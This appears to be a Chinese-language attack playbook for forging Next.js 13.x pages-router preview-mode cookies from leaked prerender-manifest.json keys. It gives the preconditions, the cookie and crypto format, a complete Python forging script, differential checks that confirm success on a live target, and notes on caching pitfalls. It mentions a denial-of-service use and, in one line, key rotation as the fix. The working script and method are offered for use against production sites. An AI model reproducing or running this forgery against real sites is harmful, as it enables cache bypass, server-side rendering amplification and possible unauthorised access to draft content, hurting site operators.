## 适用条件
1. 能读到目标 `.next/prerender-manifest.json`（路径穿越/静态误配置/源码泄露均可），或 dev/staging 与生产共用同一构建产物（密钥跨环境共享常见）。
2. 目标为 Next.js 13.x pages-router 生产站（app-router Draft Mode 格式不同，本脚本不适用）。

## Cookie 格式（依据 Next.js 13.5.11 官方 dist/server/crypto-utils.js）
- `__prerender_bypass` = previewModeId（32 hex），单独发送即进入 Draft Mode。
- `__next_preview_data` = HS256 JWT：payload `{"data":"<hex>"}`，签名 key=utf8(previewModeSigningKey)；hex = salt(64B)+iv(16B)+GCM tag(16B)+AES-256-GCM 密文；key=PBKDF2-SHA512(utf8(previewModeEncryptionKey), salt, 100000, 32)；明文=getStaticProps 收到的 previewData JSON。

## 伪造脚本（python3 + pycryptodome）
```python
import json, os, hmac, hashlib, base64
from Crypto.Cipher import AES
pv = json.load(open('prerender-manifest.json'))['preview']
sign_key = pv['previewModeSigningKey'].encode(); enc_key = pv['previewModeEncryptionKey'].encode()
def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b'=').decode()
def forge(data_json: str) -> str:
    salt, iv = os.urandom(64), os.urandom(16)
    key = hashlib.pbkdf2_hmac('sha512', enc_key, salt, 100000, 32)
    c = AES.new(key, AES.MODE_GCM, nonce=iv)
    ct, tag = c.encrypt_and_digest(data_json.encode())
    h = b64u(b'{"alg":"HS256","typ":"JWT"}'); p = b64u(json.dumps({'data':(salt+iv+tag+ct).hex()},separators=(',',':')).encode())
    s = hmac.new(sign_key, f'{h}.{p}'.encode(), hashlib.sha256).digest()
    return f'{h}.{p}.{b64u(s)}'
print(forge(json.dumps({'user':'admin'},separators=(',',':'))))
```

## 实测判据（务必做差分对照，避免误报"任意值都接受"）
- 正确签名 → 期望 200 + `"isPreview":true`/`"__N_PREVIEW":true`，Cache-Control 由 s-maxage 变 private,no-cache，无 Set-Cookie 清除 = 伪造成功。
- 同密文改随机密钥签名 → 期望服务端 Set-Cookie 清除两枚 Cookie（Expires=1970）且 Cache-Control 不变 = 签名强校验对照。

## 坑
- CloudFront/nginx 叠层缓存：x-nextjs-cache: HIT 不代表没做 Draft SSR，以响应体哈希+preview 标记为准。
- 生产 trailing-slash 308 重定向，ISR 路由要 -L 跟随。
- 数据面是否不同取决于应用是否用 preview 内容源——多数业务站 0 差异，此时价值=缓存绕过+SSR 放大（DoS 向量），不是越权读数据。
- 修复端：轮换 previewMode 三密钥（重新构建）即可让已泄露 Cookie 全部失效。